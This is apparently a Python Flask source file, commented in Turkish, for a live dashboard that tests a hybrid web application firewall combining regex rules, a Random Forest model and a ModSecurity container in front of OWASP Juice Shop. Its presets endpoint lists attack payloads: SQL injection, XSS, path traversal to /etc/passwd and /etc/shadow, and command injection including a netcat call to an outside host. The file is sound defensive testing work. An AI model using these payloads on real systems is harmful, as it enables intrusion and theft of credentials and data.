"""
Hibrit WAF Canlı Dashboard.

Bir HTTP isteği payload'unu form üzerinden alır ve 4 katmanda paralel olarak
değerlendirir:
  1) CRS Regex (yerel imza motoru)
  2) Random Forest (ML anomali)
  3) Hibrit Ağırlıklı (0.4·CRS + 0.6·ML)
  4) Canlı ModSecurity (Docker'daki gerçek WAF — http://localhost:8081)

Çalıştırma:
    python dashboard\app.py
Sonra tarayıcıdan:
    http://localhost:5000
"""
from __future__ import annotations

import sys
import time
from collections import deque
from pathlib import Path
from urllib.parse import quote

import joblib
import numpy as np
import pandas as pd
import requests
from flask import Flask, jsonify, render_template, request, Response

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from ml.features import build_features, numeric_features  # noqa: E402
from waf_engine.crs_rules import evaluate as crs_evaluate  # noqa: E402
from dashboard.log_watcher import LogWatcher  # noqa: E402

DATA_DIR = ROOT / "data"
LIVE_WAF_URL = "http://localhost:8081"
HISTORY: deque[dict] = deque(maxlen=100)

# --- Modelleri ve vektörleştiriciyi yükle ---
print("[dashboard] modeller yükleniyor...")
_bundle = joblib.load(DATA_DIR / "features.joblib")
_vectorizer = _bundle["vectorizer"]
_rf = joblib.load(DATA_DIR / "model_rf.joblib")
print("[dashboard] hazır.")


# Juice Shop SPA route'u → gerçek backend XHR URL'i çevirisi.
# Bu, Angular'ın "hash route" mekanizmasını simüle eder: tarayıcı bar'ında
# /#/search?q=X görünür ama Angular arka planda /rest/products/search?q=X
# çağrısı yapar. WAF da ancak o çağrıyı görür.
SPA_ROUTE_MAP = [
    ("/search",         "GET",  "/rest/products/search"),
    ("/login",          "POST", "/rest/user/login"),
    ("/register",       "POST", "/api/Users"),
    ("/contact",        "POST", "/api/Feedbacks"),
    ("/complain",       "POST", "/api/Complaints"),
    ("/forgot-password","POST", "/rest/user/reset-password"),
    ("/track-result",   "GET",  "/rest/track-order"),
    ("/basket",         "GET",  "/rest/basket/1"),
    ("/order-history",  "GET",  "/rest/order-history"),
    ("/administration", "GET",  "/api/Users"),
    ("/recycle",        "POST", "/api/Recycles"),
    ("/products",       "GET",  "/api/Products"),
    ("/product",        "GET",  "/api/Products"),
    ("/about",          "GET",  "/rest/admin/application-version"),
]


def translate_spa_url(raw: str) -> tuple[str, str, str | None]:
    """
    Tarayıcı bar'ından kopyalanan URL'i alıp gerçek backend isteğine çevirir.
      "http://localhost:8081/#/search?q=<script>"  → ("/rest/products/search?q=<script>", "GET", spa-route)
      "/#/search?q=<script>"                       → aynı
      "#/login"                                    → ("/rest/user/login", "POST", spa-route)
      "/rest/products/search?q=X"                  → değiştirmeden (zaten backend)
    Dönen: (backend_url, method, original_spa_route veya None)
    """
    s = raw.strip()
    # http(s):// prefix'ini at
    if s.startswith("http://") or s.startswith("https://"):
        idx = s.find("/", s.find("://") + 3)
        s = s[idx:] if idx != -1 else "/"
    # Fragment varsa onu yola çevir
    if "#" in s:
        s = s.split("#", 1)[1]
    if not s.startswith("/"):
        s = "/" + s
    # Path ve query ayır
    path, _, query = s.partition("?")
    # SPA route eşleşmesi var mı?
    for spa, method, backend in SPA_ROUTE_MAP:
        if path == spa or path.startswith(spa + "/"):
            backend_url = backend + (f"?{query}" if query else "")
            return backend_url, method, f"{spa}{('?' + query) if query else ''}"
    # Eşleşme yoksa olduğu gibi
    return s, "GET", None


def featurize_one(url: str, body: str = "", method: str = "GET"):
    """Tek bir istek için özellik vektörü üret."""
    df = pd.DataFrame([{
        "method": method,
        "url": url, "url_decoded": url,
        "body": body, "body_decoded": body,
        "content_length": len(body),
        "label": 0,
    }])
    X, _, _, _ = build_features(df, fit_vectorizer=False, vectorizer=_vectorizer)
    return X


def evaluate_all(url: str, body: str = "", method: str = "GET",
                 check_live: bool = True) -> dict:
    """4 katmanı sırayla değerlendir."""
    t0 = time.time()

    # 1) CRS regex
    crs = crs_evaluate(f"{url} {body}")
    crs_norm = min(crs.score / 15.0, 1.0)

    # 2) Random Forest
    X = featurize_one(url, body, method)
    ml_proba = float(_rf.predict_proba(X)[0, 1])
    ml_pred = ml_proba >= 0.5

    # 3) Hibrit ağırlıklı + CRS veto:
    #    CRS güçlüyse (skor ≥ 5) doğrudan engelle — ML'in düşüklüğü boğmasın.
    #    Aksi halde ağırlıklı ortalama eşiği uygula.
    weighted = 0.4 * crs_norm + 0.6 * ml_proba
    hybrid_block = (crs.score >= 5) or (weighted >= 0.5)
    hybrid_score = max(crs_norm, weighted) if crs.score >= 5 else weighted

    # 4) Canlı ModSecurity (opsiyonel — Docker ayakta değilse atla)
    live = {"available": False}
    if check_live:
        try:
            target = f"{LIVE_WAF_URL}{url}" if url.startswith("/") else \
                     f"{LIVE_WAF_URL}/?q={quote(url)}"
            if method == "POST":
                r = requests.post(target, data=body, timeout=4,
                                  allow_redirects=False)
            else:
                r = requests.get(target, timeout=4, allow_redirects=False)
            live = {
                "available": True,
                "status": r.status_code,
                "blocked": r.status_code in (403, 406, 501),
                "target": target,
            }
        except Exception as exc:
            live = {"available": False, "error": str(exc)[:120]}

    elapsed_ms = (time.time() - t0) * 1000

    result = {
        "ts": time.strftime("%H:%M:%S"),
        "url": url,
        "body": body,
        "method": method,
        "elapsed_ms": round(elapsed_ms, 1),
        "source": "form",
        "crs": {
            "score": crs.score,
            "score_norm": round(crs_norm, 3),
            "blocked": crs.blocked,
            "matched": [{"id": m[0], "family": m[1], "msg": m[2]} for m in crs.matched],
            "families": sorted(list(crs.families)),
        },
        "ml": {
            "proba": round(ml_proba, 4),
            "blocked": bool(ml_pred),
        },
        "hybrid": {
            "score": round(hybrid_score, 4),
            "blocked": bool(hybrid_block),
        },
        "live": live,
    }
    HISTORY.appendleft(result)
    return result


def _on_passive_request(entry: dict):
    """LogWatcher tarafından çağrılır — gerçek browser/curl trafiği."""
    url = entry["url"]
    method = entry["method"]
    crs = crs_evaluate(url)
    crs_norm = min(crs.score / 15.0, 1.0)
    try:
        X = featurize_one(url, "", method)
        ml_proba = float(_rf.predict_proba(X)[0, 1])
    except Exception:
        ml_proba = 0.0
    ml_pred = ml_proba >= 0.5
    weighted = 0.4 * crs_norm + 0.6 * ml_proba
    hybrid_block = (crs.score >= 5) or (weighted >= 0.5)

    mod = entry.get("modsec") or {}
    result = {
        "ts": time.strftime("%H:%M:%S"),
        "url": url,
        "body": "",
        "method": method,
        "elapsed_ms": 0,
        "source": "passive",        # Tarayıcıdan/curl'den geldi
        "client_ip": entry.get("ip"),
        "user_agent": entry.get("ua"),
        "crs": {
            "score": crs.score,
            "score_norm": round(crs_norm, 3),
            "blocked": crs.blocked,
            "matched": [{"id": m[0], "family": m[1], "msg": m[2]} for m in crs.matched],
            "families": sorted(list(crs.families)),
        },
        "ml": {"proba": round(ml_proba, 4), "blocked": bool(ml_pred)},
        "hybrid": {"score": round(weighted, 4), "blocked": bool(hybrid_block)},
        "live": {
            "available": True,
            "status": entry["status"],
            "blocked": entry["blocked_live"],
            "rule_ids": mod.get("rule_ids", []),
            "messages": mod.get("messages", []),
        },
    }
    HISTORY.appendleft(result)


# LogWatcher'ı başlat — Docker konteyneri ayaksa otomatik bağlanır
_watcher = LogWatcher("waf-modsecurity", _on_passive_request)
_watcher.start()
print("[dashboard] log watcher başlatıldı (waf-modsecurity)")


def _on_browser_observe(raw_url: str, type_hint: str = "hashchange"):
    """Tarayıcı tarafında çalışan hook'tan gelen URL — fragment dahil."""
    backend_url, method, spa = translate_spa_url(raw_url)
    # Fragment + path tabanlı analiz (WAF görmese bile değerlendirelim)
    eval_target = backend_url
    crs = crs_evaluate(eval_target)
    crs_norm = min(crs.score / 15.0, 1.0)
    try:
        X = featurize_one(eval_target, "", method)
        ml_proba = float(_rf.predict_proba(X)[0, 1])
    except Exception:
        ml_proba = 0.0
    ml_pred = ml_proba >= 0.5
    weighted = 0.4 * crs_norm + 0.6 * ml_proba
    hybrid_block = (crs.score >= 5) or (weighted >= 0.5)

    display = raw_url
    if spa:
        display = f"{spa}  →  {backend_url}"

    result = {
        "ts": time.strftime("%H:%M:%S"),
        "url": display,
        "body": "",
        "method": method,
        "elapsed_ms": 0,
        "source": "browser",
        "browser_event": type_hint,
        "crs": {
            "score": crs.score,
            "score_norm": round(crs_norm, 3),
            "blocked": crs.blocked,
            "matched": [{"id": m[0], "family": m[1], "msg": m[2]} for m in crs.matched],
            "families": sorted(list(crs.families)),
        },
        "ml": {"proba": round(ml_proba, 4), "blocked": bool(ml_pred)},
        "hybrid": {"score": round(weighted, 4), "blocked": bool(hybrid_block)},
        "live": {
            "available": False,
            "error": "fragment sunucuya hiç gitmedi (RFC 3986)",
        },
    }
    HISTORY.appendleft(result)


# Tarayıcının yapıştırdığı snippet'ten 1x1 piksel ile çağrılır (CORS-free)
_PIXEL = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00,\x00\x00"
          b"\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")


_SNIPPET_JS = """
(function(){
  if (window.__WAF_HOOK__) return;
  window.__WAF_HOOK__ = true;
  var DASH = "http://localhost:5000";
  function ping(ev){
    new Image().src = DASH + "/api/observe?ev=" + ev +
      "&url=" + encodeURIComponent(location.href) + "&t=" + Date.now();
  }
  addEventListener("hashchange", function(){ ping("hashchange"); });
  addEventListener("popstate",  function(){ ping("popstate"); });
  var origPush = history.pushState;
  history.pushState = function(){ var r = origPush.apply(this, arguments); ping("pushState"); return r; };
  var origRepl = history.replaceState;
  history.replaceState = function(){ var r = origRepl.apply(this, arguments); ping("replaceState"); return r; };
  ping("initial");
  console.log("\\u{1F6E1}\\uFE0F WAF Dashboard hook kuruldu — adres cubugundaki degisimler 5000'e iletilecek");
})();
"""


app = Flask(__name__)


@app.route("/api/observe")
def api_observe():
    url = request.args.get("url", "")
    ev = request.args.get("ev", "hashchange")
    if url:
        try:
            _on_browser_observe(url, ev)
        except Exception as exc:
            print(f"[observe] {exc}", flush=True)
    resp = app.response_class(_PIXEL, mimetype="image/gif")
    resp.headers["Cache-Control"] = "no-store"
    resp.headers["Access-Control-Allow-Origin"] = "*"
    return resp


@app.route("/api/snippet.js")
def api_snippet():
    return _SNIPPET_JS, 200, {"Content-Type": "application/javascript",
                              "Access-Control-Allow-Origin": "*"}


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/test", methods=["POST"])
def api_test():
    data = request.get_json(force=True)
    raw_url = data.get("url") or "/"
    body = data.get("body") or ""
    user_method = (data.get("method") or "GET").upper()
    check_live = bool(data.get("check_live", True))

    # SPA route mu? Backend'e çevir.
    backend_url, mapped_method, spa = translate_spa_url(raw_url)
    method = mapped_method if spa else user_method

    result = evaluate_all(backend_url, body, method, check_live)
    if spa:
        # Kullanıcıya gösterilecek meta
        result["spa_translation"] = {
            "original": raw_url,
            "spa_route": spa,
            "backend_url": backend_url,
            "backend_method": method,
        }
        # Geçmiş tablosunda da yansısın
        result["url"] = f"{spa}  →  {backend_url}"
    return jsonify(result)


@app.route("/api/history")
def api_history():
    return jsonify(list(HISTORY))


@app.route("/api/presets")
def api_presets():
    # Juice Shop'un GERÇEK REST endpoint'lerine yönelik saldırılar — WAF'ı bu
    # SPA'yı koruyormuş gibi konumlandırıyoruz. # (hash) URL fragment'ları
    # sunucuya gitmediği için sadece query string parametreleri kullanılır.
    # Tarayıcıdan yapıştırılan SPA URL'leri (#/...) — dashboard otomatik
    # backend endpoint'ine çevirir. Kullanıcı Juice Shop'taki gerçek URL'leri
    # kullanır gibi hissedebilir.
    return jsonify({
        "Normal (Juice Shop SPA URL'leri)": [
            "http://localhost:8081/#/search?q=apple",
            "http://localhost:8081/#/search?q=lemon",
            "http://localhost:8081/#/products",
            "http://localhost:8081/#/about",
            "/rest/products/search?q=banana",
        ],
        "SQL Injection (SPA URL veya direkt)": [
            "http://localhost:8081/#/search?q=apple' OR '1'='1",
            "http://localhost:8081/#/search?q=' UNION SELECT username,password FROM Users--",
            "http://localhost:8081/#/search?q=';DROP TABLE Users--",
            "http://localhost:8081/#/search?q=apple' AND SLEEP(5)--",
            "http://localhost:8081/#/login?email=admin'--&password=anything",
        ],
        "XSS (SPA URL veya direkt)": [
            "http://localhost:8081/#/search?q=<script>alert(1)</script>",
            "http://localhost:8081/#/search?q=<img src=x onerror=alert(1)>",
            "http://localhost:8081/#/search?q=<svg/onload=alert(document.cookie)>",
            "http://localhost:8081/#/contact?comment=<iframe src=javascript:alert(1)>",
            "http://localhost:8081/#/search?q=\"><script>alert(String.fromCharCode(88,83,83))</script>",
        ],
        "Path Traversal / LFI": [
            "/ftp/../../../etc/passwd",
            "/ftp/..%2f..%2f..%2fetc%2fshadow",
            "/ftp/....//....//etc/passwd",
        ],
        "Command Injection": [
            "/rest/admin/ping?host=127.0.0.1;cat /etc/passwd",
            "/rest/products/import?url=|nc 10.0.0.1 4444",
        ],
    })


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000, debug=False)
